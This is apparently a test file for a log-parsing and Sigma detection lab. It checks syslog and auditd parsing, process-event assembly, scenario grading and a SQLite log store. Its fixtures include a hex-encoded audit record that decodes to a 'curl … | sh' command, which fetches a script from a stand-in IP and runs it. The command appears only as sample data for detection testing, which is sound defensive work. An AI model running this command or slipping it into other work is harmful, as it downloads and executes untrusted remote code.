/** The lab's parsers and scenario grading, on lines captured from the guest (lab/vm). */
import { beforeAll, describe, expect, it } from "bun:test";
import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { evaluate, initSync } from "@/lib/rsigma-wasm/pkg/rsigma_wasm";
import { parseAuditLine, ProcessAssembler } from "@/lib/lab/audit";
import { Ingest, eventsFor, type LabEvent } from "@/lib/lab/ingest";
import { parseScenario, runScenario, scenarioOutcome, type Evaluate, type Guest } from "@/lib/lab/scenario";
import { LineBuffer, parseSyslogLine } from "@/lib/lab/syslog";

const syslog = (app: string, msg: string, pri = 38) => `<${pri}>1 2026-12-20T16:31:44.120+00:00 lab ${app} 1610 - - ${msg}`;
const audit = (record: string) => syslog("audit", record, 182).replace(" 1610 ", " - ");

const EXEC = [
  'type=SYSCALL msg=audit(1797784300.100:41): arch=40000003 syscall=11 success=yes exit=0 a0=b7f a1=b7e a2=b7d a3=b7c items=2 ppid=1595 pid=1613 auid=4294967295 uid=0 gid=0 tty=ttyS0 comm="sh" exe="/bin/busybox" key="exec"\x1dARCH=i386 SYSCALL=execve UID="root"',
  'type=EXECVE msg=audit(1797784300.100:41): argc=3 a0="sh" a1="-c" a2=6375726C202D7320687474703A2F2F3139382E35312E3130302E372F692E7368207C207368',
  'type=CWD msg=audit(1797784300.100:41): cwd="/root"',
  'type=PATH msg=audit(1797784300.100:41): item=0 name="/bin/sh" inode=10 nametype=NORMAL',
  "type=PROCTITLE msg=audit(1797784300.100:41): proctitle=7368002D63006375726C",
  'type=SYSCALL msg=audit(1797784300.200:42): arch=40000003 syscall=11 success=yes exit=0 items=2 ppid=1613 pid=1614 uid=0 comm="curl" exe="/usr/bin/curl" key="exec"',
  'type=EXECVE msg=audit(1797784300.200:42): argc=3 a0="curl" a1="-s" a2="http://198.51.100.7/i.sh"',
  'type=PROCTITLE msg=audit(1797784300.200:42): proctitle="curl"',
];

describe("syslog", () => {
  it("parses an RFC 5424 line", () => {
    expect(parseSyslogLine(syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064"))).toEqual({
      facility: "auth",
      severity: "info",
      time: "2026-12-20T16:31:44.120+00:00",
      host: "lab",
      app: "sshd-session",
      pid: "1610",
      message: "Invalid user oracle from 127.0.0.1 port 33064",
    });
  });

  it("rejects boot noise", () => {
    expect(parseSyslogLine("[    0.087161] audit: enabled")).toBeNull();
    expect(parseSyslogLine("<999>1 x")).toBeNull();
  });

  it("splits serial bytes into lines", () => {
    const lines: string[] = [];
    const buffer = new LineBuffer((l) => lines.push(l));
    for (const byte of new TextEncoder().encode("one\n\ntwo é\npartial")) buffer.push(byte);
    expect(lines).toEqual(["one", "two é"]);
  });
});

describe("audit records", () => {
  it("decodes hex-encoded arguments and keeps the SYSCALL record's numeric a0", () => {
    expect(parseAuditLine(EXEC[1])!.fields.a2).toBe("curl -s http://198.51.100.7/i.sh | sh");
    expect(parseAuditLine(EXEC[0])!.fields).toMatchObject({ a0: "b7f", exe: "/bin/busybox", key: "exec", UID: "root" });
    expect(parseAuditLine(EXEC[4])!.fields.proctitle).toBe("sh -c curl");
  });

  it("builds process_creation events with the parent's command line", () => {
    const assembler = new ProcessAssembler();
    const out = EXEC.map((l) => assembler.push(parseAuditLine(l)!)).filter((e) => e !== null);
    expect(out).toEqual([
      {
        Image: "/bin/busybox",
        CommandLine: "sh -c curl -s http://198.51.100.7/i.sh | sh",
        ProcessId: 1613,
        ParentProcessId: 1595,
        User: "root",
        CurrentDirectory: "/root",
        AuditKey: "exec",
      },
      {
        Image: "/usr/bin/curl",
        CommandLine: "curl -s http://198.51.100.7/i.sh",
        ProcessId: 1614,
        ParentProcessId: 1613,
        ParentImage: "/bin/busybox",
        ParentCommandLine: "sh -c curl -s http://198.51.100.7/i.sh | sh",
        User: "0",
        AuditKey: "exec",
      },
    ]);
  });
});

describe("ingest", () => {
  const ingest = new Ingest();
  const events = [
    ...ingest.line(syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064")),
    ...ingest.line(syslog("useradd", "new user: name=svc-backup, UID=1001", 86)),
    ...EXEC.flatMap((l) => ingest.line(audit(l))),
    ...ingest.line("not syslog"),
  ];

  it("numbers events in order and counts dropped lines", () => {
    expect(events.map((e) => e.id)).toEqual(events.map((_, i) => i + 1));
    expect(events.filter((e) => e.source === "process_creation")).toHaveLength(2);
    expect(events.filter((e) => e.source === "auditd")).toHaveLength(EXEC.length);
    expect(ingest.dropped).toBe(1);
  });

  it("routes a rule's logsource to the events it reads", () => {
    const count = (logsource: Record<string, string>) => eventsFor(logsource, events).length;
    expect(count({ product: "linux", service: "sshd" })).toBe(1);
    expect(count({ product: "linux", service: "auth" })).toBe(2);
    expect(count({ product: "linux", service: "auditd" })).toBe(EXEC.length);
    expect(count({ product: "linux", category: "process_creation" })).toBe(2);
    expect(count({ product: "windows", category: "process_creation" })).toBe(0);
  });
});

describe("scenarios", () => {
  const dir = fileURLToPath(new URL("../../../../lab/scenarios", import.meta.url));
  const scenarios = readdirSync(dir)
    .filter((f) => f.endsWith(".yml"))
    .map((f) => parseScenario(readFileSync(join(dir, f), "utf8")));

  beforeAll(() => {
    initSync({ module: readFileSync(fileURLToPath(new URL("../../rsigma-wasm/pkg/rsigma_wasm_bg.wasm", import.meta.url))) });
  });

  const evaluateRule: Evaluate = async (rule, rows) => {
    const result = JSON.parse(evaluate(rule, JSON.stringify(rows), "[]", "[]")) as { matches?: { index: number }[]; error?: string };
    return { matches: (result.matches ?? []).map((m) => m.index), error: result.error };
  };

  it("parse, with unique ids and rules rsigma accepts", async () => {
    expect(scenarios.length).toBeGreaterThan(3);
    expect(new Set(scenarios.map((s) => s.id)).size).toBe(scenarios.length);
    for (const s of scenarios) expect((await evaluateRule(s.rule, [{ message: "x" }])).error ?? null).toBeNull();
  });

  /** A guest that answers each command with canned lines, and the runner's markers as the real one does. */
  function fakeGuest(replies: Record<string, string[]>): Guest {
    const ingest = new Ingest();
    const log: LabEvent[] = [];
    let serial = 100;
    const exec = (command: string) => [
      `type=SYSCALL msg=audit(1797784300.100:${++serial}): syscall=11 success=yes ppid=1 pid=${serial} uid=0 exe="/bin/busybox" key="exec"`,
      `type=EXECVE msg=audit(1797784300.100:${serial}): argc=${command.split(" ").length} ${command
        .split(" ")
        .map((a, i) => `a${i}="${a}"`)
        .join(" ")}`,
      `type=PROCTITLE msg=audit(1797784300.100:${serial}): proctitle="x"`,
    ];
    return {
      async run(command) {
        for (const l of exec(command)) log.push(...ingest.line(audit(l)));
        if (command.startsWith("logger -t lab-marker ")) log.push(...ingest.line(syslog("lab-marker", command.split(" ")[3], 13)));
        for (const l of replies[command] ?? []) log.push(...ingest.line(l));
      },
      events: () => log,
      waitFor: async (predicate) => {
        if (!predicate(log)) throw new Error("timeout");
      },
    };
  }

  it("grades each step on the events its command produced", async () => {
    const scenario = scenarios.find((s) => s.id === "ssh-invalid-user")!;
    const guest = fakeGuest({ [scenario.steps[0].run]: [syslog("sshd-session", "Invalid user oracle from 127.0.0.1 port 33064")] });
    const result = await runScenario(scenario, guest, evaluateRule);
    expect(result.steps.map((s) => [s.fired, s.pass, s.events.length])).toEqual([
      [true, true, 1],
      [false, true, 0],
    ]);
    expect(scenarioOutcome(result).ok).toBe(true);
  });

  it("fails a scenario whose rule stays silent, and a gap scenario that passes", async () => {
    const scenario = scenarios.find((s) => s.id === "ssh-invalid-user")!;
    const silent = await runScenario(scenario, fakeGuest({}), evaluateRule);
    expect(scenarioOutcome(silent).ok).toBe(false);
    expect(scenarioOutcome({ ...silent, scenario: { ...scenario, gap: "reason" } }).ok).toBe(true);
    const passing = await runScenario(scenario, fakeGuest({ [scenario.steps[0].run]: [syslog("sshd", "Invalid user x")] }), evaluateRule);
    expect(scenarioOutcome({ ...passing, scenario: { ...scenario, gap: "reason" } }).ok).toBe(false);
  });
});

describe("log store", () => {
  it("stores events and answers read queries over the views", async () => {
    const { default: init } = await import("@sqlite.org/sqlite-wasm");
    const { LogStore } = await import("@/lib/lab/store");
    const store = LogStore.open(await init());
    const ingest = new Ingest();
    store.insert([...ingest.line(syslog("useradd", "new user: name=svc-backup", 86)), ...EXEC.flatMap((l) => ingest.line(audit(l)))]);
    expect(store.count()).toBe(1 + EXEC.length + 2);
    expect(store.query("SELECT Image, CommandLine FROM process_creation ORDER BY id").rows).toEqual([
      ["/bin/busybox", "sh -c curl -s http://198.51.100.7/i.sh | sh"],
      ["/usr/bin/curl", "curl -s http://198.51.100.7/i.sh"],
    ]);
    expect(store.query("SELECT program, facility FROM syslog").rows).toEqual([["useradd", "authpriv"]]);
    expect(() => store.query("DELETE FROM events")).toThrow("SELECT");
    store.close();
  });
});
